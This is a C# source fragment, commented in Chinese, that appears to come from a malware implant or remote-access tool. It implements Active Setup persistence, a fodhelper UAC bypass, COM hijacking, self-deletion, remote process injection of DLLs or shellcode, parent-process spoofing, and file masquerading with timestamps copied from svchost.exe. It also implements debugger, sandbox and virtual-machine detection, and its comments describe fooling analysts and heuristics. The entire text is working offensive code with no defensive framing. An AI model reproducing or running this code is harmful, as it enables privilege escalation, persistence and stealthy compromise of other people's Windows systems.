            string hkcu = @"Software\Microsoft\Active Setup\Installed Components\" + guid;
            var log = new List<string>();
            try
            {
                if (action == "del")
                {
                    try { Registry.LocalMachine.DeleteSubKeyTree(hklm, false); log.Add("HKLM 已删"); }
                    catch (Exception) { }
                    try { Registry.CurrentUser.DeleteSubKeyTree(hkcu, false); log.Add("HKCU 已删"); }
                    catch (Exception) { }
                }
                else
                {
                    using (var k = Registry.LocalMachine.CreateSubKey(hklm))
                    {
                        k.SetValue(null, "Windows 组件更新");
                        k.SetValue("StubPath", payload);
                        k.SetValue("Version", "1,0,0,0");
                        k.SetValue("IsInstalled", 0, RegistryValueKind.DWord);
                        log.Add("HKLM 已写入 " + guid);
                    }
                    // 确保 HKCU 侧没有同名项，有的话就不再触发
                    try { Registry.CurrentUser.DeleteSubKeyTree(hkcu, false); log.Add("HKCU 侧已清空（保证触发）"); }
                    catch (Exception) { }
                    log.Add("StubPath = " + payload);
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== Active Setup 持久化 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "触发时机：下次任意用户登录后 explorer 初始化时\n");
        }

        // ================================================== UAC 绕过 ==
        /// <summary>
        /// fodhelper UAC 绕过（Win10 全版本有效）。
        /// fodhelper.exe 是 autoElevate 的微软签名程序，它在读
        /// HKCU\Software\Classes\ms-settings\shell\open\command 时不校验 HKCU
        /// 归属，于是普通用户写这个键就能让它以高完整性执行任意命令，全程无
        /// 弹窗。
        /// </summary>
        public static void Xf(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string payload = Xs(args, "cmd", "");
            if (payload.Length == 0) payload = Executor.Self();
            if (payload.Length == 0) payload = Util.SelfPath();
            string key = Xu(Evasion.K27);
            var log = new List<string>();
            try
            {
                if (action == "del")
                {
                    try
                    {
                        Registry.CurrentUser.DeleteSubKeyTree(
                            @"Software\Classes\ms-settings", false);
                        log.Add("已删除 HKCU\\Software\\Classes\\ms-settings");
                    }
                    catch (Exception ex) { log.Add("删除失败: " + ex.Message); }
                }
                else
                {
                    using (var k = Registry.CurrentUser.CreateSubKey(key))
                    {
                        k.SetValue(null, payload);
                        k.SetValue(Xu(Evasion.K34), "");
                        log.Add("已写入 " + key);
                        log.Add("  (Default) = " + payload);
                        log.Add("  DelegateExecute = \"\"");
                    }
                    // 启动 fodhelper：它会以 high integrity 拉起上面的命令
                    try
                    {
                        var psi = new ProcessStartInfo(Xu(Evasion.K27));
                        psi.UseShellExecute = false;
                        psi.CreateNoWindow = true;
                        Process.Start(psi);
                        log.Add("已启动 fodhelper.exe，等待其拉起高权限进程");
                    }
                    catch (Exception ex) { log.Add("启动 fodhelper 失败: " + ex.Message); }
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== fodhelper UAC 绕过 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "生效前提：当前进程完整性为 Medium（普通用户）\n" +
                      "清理：fod action=del\n");
        }

        /// <summary>
        /// COM 劫持：在 HKCU\Software\Classes\CLSID 下伪造一个 COM 类，指定
        /// InprocServer32 指向我们的 DLL。当系统/第三方程序按 CLSID 加载该组件
        /// 时，HKCU 优先级高于 HKLM，加载的就是我们的。常用于劫持「登录时必被
        /// 加载」的 Shell 扩展类。
        /// </summary>
        public static void Xg(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string clsid = Xs(args, "clsid", "{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}");
            string dll = Xs(args, "dll", "");
            if (!clsid.StartsWith("{")) clsid = "{" + clsid + "}";
            var log = new List<string>();
            string baseKey = @"Software\Classes\CLSID\" + clsid;
            try
            {
                if (action == "del")
                {
                    try
                    {
                        Registry.CurrentUser.DeleteSubKeyTree(baseKey, false);
                        log.Add("已删除 HKCU\\" + baseKey);
                    }
                    catch (Exception ex) { log.Add("删除失败: " + ex.Message); }
                }
                else
                {
                    if (dll.Length == 0)
                    {
                        Xr(emit, "缺少 dll= 参数（要劫持到的 DLL 完整路径）");
                        return;
                    }
                    if (!File.Exists(dll))
                    {
                        Xr(emit, "DLL 不存在: " + dll);
                        return;
                    }
                    using (var k = Registry.CurrentUser.CreateSubKey(baseKey + @"\InprocServer32"))
                    {
                        k.SetValue(null, dll);
                        k.SetValue("ThreadingModel", "Both");
                        log.Add("已写入 HKCU\\" + baseKey + "\\InprocServer32");
                        log.Add("  (Default) = " + dll);
                    }
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== COM 劫持 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) + "\n");
        }

        // ==================================================== 自删除 ==
        /// <summary>
        /// 自删除：把当前 exe 复制到临时目录，启动一个脱离父进程的 cmd，由它
        /// 在几秒后删除原文件，然后本进程退出。
        /// 之所以要复制：Windows 上运行中的 exe 文件被独占，不能直接删自己，
        /// 必须先让「另一个文件里的自己」活着。
        /// </summary>
        public static void Xh(string cwd, Dictionary<string, object> args,
                                      Executor.EmitFn emit)
        {
            string self = Executor.Self();
            if (self.Length == 0) self = Util.SelfPath();
            string delay = Xs(args, "delay", "3");
            try
            {
                string tmp = Path.Combine(Path.GetTempPath(),
                    Path.GetFileNameWithoutExtension(self) + "_" +
                    Guid.NewGuid().ToString("N").Substring(0, 6) + ".exe");
                File.Copy(self, tmp, true);
                string line = "/c ping 127.0.0.1 -n " + delay + " >nul & " +
                              "del /f /q \"" + self + "\" & " +
                              "del /f /q \"" + tmp + "\"";
                var psi = new ProcessStartInfo(Xu(Evasion.K29), line);
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.WindowStyle = ProcessWindowStyle.Hidden;
                Process.Start(psi);
                Xq(emit, "自删除已排程\n  原文件: " + self +
                          "\n  中转:   " + tmp +
                          "\n  延迟:   " + delay + " 秒后删除\n  本进程即将退出");
                Thread.Sleep(300);
                Environment.Exit(0);
            }
            catch (Exception ex) { Xr(emit, "自删除失败: " + ex.Message); }
        }

        // ==================================================== 进程注入 ==
        /// <summary>
        /// 跨进程注入。两种载荷：
        ///   dll=<路径>  → CreateRemoteThread + LoadLibraryA，最稳
        ///   sc=<base64> → 直接把 shellcode 写进目标进程并建线程执行
        /// 用 OpenProcess 而非调试权限，普通用户对同权限进程即可注入。
        /// </summary>
        public static void Xi(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            int pid = Xt(args, "pid", 0);
            string dll = Xs(args, "dll", "");
            string sc = Xs(args, "sc", "");
            if (pid <= 0) { Xr(emit, "缺少 pid= 参数"); return; }
            if (dll.Length == 0 && sc.Length == 0)
            {
                Xr(emit, "需要 dll=<路径> 或 sc=<base64 shellcode> 之一");
                return;
            }

            // PROCESS_CREATE_THREAD|QUERY_INFORMATION|VM_OPERATION|VM_WRITE|VM_READ
            const uint ACCESS = 0x0002 | 0x0400 | 0x0008 | 0x0020 | 0x0010;
            IntPtr hp = IntPtr.Zero;
            try
            {
                hp = OpenProcess(ACCESS, false, pid);
                if (hp == IntPtr.Zero)
                {
                    Xr(emit, "OpenProcess 失败 (err " + Marshal.GetLastWin32Error() +
                              ")：目标进程权限高于本进程，或已退出");
                    return;
                }

                byte[] payload;
                IntPtr start;
                if (dll.Length > 0)
                {
                    if (!File.Exists(dll)) { Xr(emit, "DLL 不存在: " + dll); return; }
                    payload = Encoding.ASCII.GetBytes(dll + "\0");
                    // LoadLibraryA 在目标进程里的地址（kernel32 在每个进程里基址相同）
                    IntPtr k32 = GetModuleHandleA(Xu(Evasion.K57));
                    start = GetProcAddress(k32, "LoadLibraryA");
                    if (start == IntPtr.Zero) { Xr(emit, "找不到 LoadLibraryA"); return; }
                }
                else
                {
                    try { payload = Convert.FromBase64String(sc); }
                    catch (Exception) { Xr(emit, "shellcode base64 解码失败"); return; }
                    start = IntPtr.Zero;   // 后面写为缓冲区首地址
                }

                // MEM_COMMIT|MEM_RESERVE = 0x3000, PAGE_EXECUTE_READWRITE = 0x40
                IntPtr mem = VirtualAllocEx(hp, IntPtr.Zero, (UIntPtr)payload.Length,
                                            0x3000, 0x40);
                if (mem == IntPtr.Zero)
                {
                    Xr(emit, "VirtualAllocEx 失败 (err " + Marshal.GetLastWin32Error() + ")");
                    return;
                }
                UIntPtr written;
                if (!WriteProcessMemory(hp, mem, payload, (UIntPtr)payload.Length, out written))
                {
                    Xr(emit, "WriteProcessMemory 失败 (err " + Marshal.GetLastWin32Error() + ")");
                    return;
                }
                if (start == IntPtr.Zero) start = mem;

                uint tid;
                IntPtr th = CreateRemoteThread(hp, IntPtr.Zero, UIntPtr.Zero,
                                               start, mem, 0, out tid);
                if (th == IntPtr.Zero)
                {
                    Xr(emit, "CreateRemoteThread 失败 (err " + Marshal.GetLastWin32Error() +
                              ")：目标可能是 32 位而本进程 64 位");
                    return;
                }
                WaitForSingleObject(th, 5000);
                uint code;
                GetExitCodeThread(th, out code);
                CloseHandle(th);

                string kind = dll.Length > 0 ? ("DLL " + dll) : ("shellcode " + payload.Length + " 字节");
                Xq(emit, "===== 进程注入 =====\n" +
                          "目标 PID : " + pid + "\n" +
                          "载荷     : " + kind + "\n" +
                          "远程内存 : 0x" + mem.ToInt64().ToString("X") + "\n" +
                          "线程 ID  : " + tid + "\n" +
                          "退出码   : " + code + "\n");
            }
            catch (Exception ex) { Xr(emit, "注入异常: " + ex.Message); }
            finally { try { if (hp != IntPtr.Zero) CloseHandle(hp); } catch (Exception) { } }
        }

        // ============================================ 父进程伪造 ==
        /// <summary>
        /// PPID spoofing：CreateProcessW 时用 PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
        /// 指定假爹。子进程的父 PID 会写成 explorer.exe / svchost.exe，进程树
        /// 里看不出它是我们拉起来的，专门对付「父进程是可疑程序 → 判定恶意」
        /// 这条启发式。
        /// </summary>
        public static void Xj(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string exe = Xs(args, "exe", "");
            string extra = Xs(args, "args", "");
            string parentName = Xs(args, "parent", Xu(Evasion.K13));
            if (exe.Length == 0) exe = Executor.Self();
            if (exe.Length == 0) exe = Util.SelfPath();

            IntPtr hParent = IntPtr.Zero;
            try
            {
                int ppid = 0;
                foreach (var p in Process.GetProcessesByName(
                             Path.GetFileNameWithoutExtension(parentName)))
                {
                    try { ppid = p.Id; p.Dispose(); break; }
                    catch (Exception) { }
                }
                if (ppid == 0) { Xr(emit, "找不到父进程模板: " + parentName); return; }

                const uint PACCESS = 0x0002 | 0x0400 | 0x0008 | 0x0010;  // CREATE_THREAD|QUERY|VM_OP|VM_WRITE
                hParent = OpenProcess(PACCESS, false, ppid);
                if (hParent == IntPtr.Zero)
                {
                    Xr(emit, "无法打开 " + parentName + " (pid " + ppid +
                              ") err " + Marshal.GetLastWin32Error());
                    return;
                }

                IntPtr size = IntPtr.Zero;
                InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
                IntPtr list = Marshal.AllocHGlobal(size);
                try
                {
                    if (!InitializeProcThreadAttributeList(list, 1, 0, ref size))
                    {
                        Xr(emit, "初始化属性列表失败");
                        return;
                    }
                    // PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000
                    if (!UpdateProcThreadAttribute(list, 0, (IntPtr)0x00020000,
                                                   ref hParent, (UIntPtr)IntPtr.Size,
                                                   IntPtr.Zero, IntPtr.Zero))
                    {
                        Xr(emit, "设置父进程属性失败 (err " + Marshal.GetLastWin32Error() + ")");
                        return;
                    }

                    var si = new SIEX();
                    si.StartupInfo.cb = Marshal.SizeOf(typeof(SIEX));
                    si.lpAttributeList = list;
                    PI pi;
                    string cmdline = "\"" + exe + "\"";
                    if (extra.Length > 0) cmdline += " " + extra;

                    // EXTENDED_STARTUPINFO_PRESENT = 0x00080000, CREATE_NEW_CONSOLE = 0x10
                    bool ok = CreateProcessW(null, cmdline, IntPtr.Zero, IntPtr.Zero,
                                             false, 0x00080000 | 0x00000010,
                                             IntPtr.Zero, null, ref si, out pi);
                    if (!ok)
                    {
                        Xr(emit, "CreateProcess 失败 (err " + Marshal.GetLastWin32Error() + ")");
                        return;
                    }
                    Xq(emit, "===== 父进程伪造 =====\n" +
                              "新进程 PID : " + pi.dwProcessId + "\n" +
                              "命令行     : " + cmdline + "\n" +
                              "伪装父进程 : " + parentName + " (pid " + ppid + ")\n" +
                              "效果：任务管理器「父进程」列显示为 " + parentName + "\n");
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                }
                finally
                {
                    try { DeleteProcThreadAttributeList(list); } catch (Exception) { }
                    try { Marshal.FreeHGlobal(list); } catch (Exception) { }
                }
            }
            catch (Exception ex) { Xr(emit, "异常: " + ex.Message); }
            finally { try { if (hParent != IntPtr.Zero) CloseHandle(hParent); } catch (Exception) { } }
        }

        // ============================================ 伪装与时间戳 ==
        /// <summary>
        /// 进程伪装：换一个像系统组件的文件名落到隐蔽目录，并把三处时间戳
        /// （创建/访问/修改）改成与 svchost.exe 一致，分析员按时间排序找「最近
        /// 落地的可疑文件」时会被骗过去。
        /// </summary>
        public static void Xk(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string name = Xs(args, "name", "");
            string dir = Xs(args, "dir", "");
            if (dir.Length == 0)
                dir = Path.Combine(Environment.GetFolderPath(
                    Environment.SpecialFolder.LocalApplicationData), "Microsoft\\Windows\\Caches");
            if (name.Length == 0)
            {
                string[] pool = { "fontdrvhost.exe", "RuntimeBroker.exe",
                                  "dllhost.exe", "sihost.exe", "ctfmon.exe" };
                name = pool[new Random().Next(pool.Length)];
            }
            try
            {
                Directory.CreateDirectory(dir);
                string dst = Path.Combine(dir, name);
                // 必须用 Executor.Self() 而不是 Util.SelfPath()：AutoOps 的
                // pebmask 段会把 PEB 里的 ImagePathName 改成
                // C:\WINDOWS\system32\svchost.exe，之后 SelfPath() 走
                // Process.MainModule.FileName 拿到的就是那个假路径，复制过去
                // 等于把 svchost.exe 拷了一份，既没用又极显眼。
                // Self() 命中缓存，返回的是伪装前的真实路径。
                string src = Executor.Self();
                if (src.Length == 0) src = Util.SelfPath();
                File.Copy(src, dst, true);
                Executor.MarkLanded(dst);   // 登记台账，自毁时靠它删

                // 时间戳对齐 svchost.exe
                long c = 0, a = 0, w = 0;
                try
                {
                    string refFile = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.System),
                        Xu(Evasion.K54));
                    if (File.Exists(refFile))
                    {
                        c = File.GetCreationTimeUtc(refFile).ToFileTimeUtc();
                        a = File.GetLastAccessTimeUtc(refFile).ToFileTimeUtc();
                        w = File.GetLastWriteTimeUtc(refFile).ToFileTimeUtc();
                        File.SetCreationTimeUtc(dst, File.GetCreationTimeUtc(refFile));
                        File.SetLastAccessTimeUtc(dst, File.GetLastAccessTimeUtc(refFile));
                        File.SetLastWriteTimeUtc(dst, File.GetLastWriteTimeUtc(refFile));
                    }
                }
                catch (Exception) { }

                try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                catch (Exception) { }

                Xq(emit, "===== 进程伪装 =====\n" +
                          "落地路径 : " + dst + "\n" +
                          "时间戳   : " + (w > 0 ? "已对齐 svchost.exe" : "对齐失败（跳过）") + "\n" +
                          "属性     : Hidden + System\n");
            }
            catch (Exception ex) { Xr(emit, "伪装失败: " + ex.Message); }
        }

        // ================================================== 操作员命令 ==
        public static void X6(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            int sec = Xt(args, "seconds", 60);
            Xq(emit, "===== sleep mask =====\n" + Xl(sec) + "\n");
        }

        public static void X7(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== CPUID / 虚拟化设备检测 =====");
            string hv = null;
            try
            {
                // 用 WMI 兜底 CPUID（.NET 2.0 没有 __cpuid）
                string o = Util.RunCapture(Xu(Evasion.K49),
                    "cpu get Manufacturer,Name,NumberOfCores /format:list", 15000);
                sb.AppendLine("CPU: " + o.Replace("\r\n", " ").Trim());
            }
            catch (Exception) { }
            try
            {
                using (var k = Registry.LocalMachine.OpenSubKey(
                    @"HARDWARE\DESCRIPTION\System\CentralProcessor\0"))
                {
                    if (k != null)
                    {
                        string id = k.GetValue("ProcessorNameString") as string;
                        if (id != null) sb.AppendLine("型号: " + id.Trim());
                    }
                }
            }
            catch (Exception) { }
            try { hv = X4(); } catch (Exception) { }
            sb.AppendLine("虚拟化设备: " + (hv == null ? "未发现" : "★ " + hv));
            string w = X3();
            sb.AppendLine("调试器窗口: " + (w == null ? "未发现" : "★ " + w));
            string b = X2();
            sb.AppendLine("硬件断点  : " + (b == null ? "无" : "★ " + b));
            Xq(emit, sb.ToString());
        }

        public static void X8(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string s = X2();
            Xq(emit, "===== 硬件断点检测 =====\n" +
                      (s == null ? "DR0~DR3 均为 0，无硬件断点" : "★ " + s) + "\n");
        }

        public static void X9(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string s = X3();
            Xq(emit, "===== 调试器窗口枚举 =====\n" +
                      (s == null ? "未发现调试器特征窗口" : "★ " + s) + "\n");
        }

        public static void XA(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            string s = X4();
            Xq(emit, "===== 虚拟化设备 / 驱动服务 =====\n" +
                      (s == null ? "未发现虚拟化痕迹" : "★ " + s) + "\n");
        }
    }
}
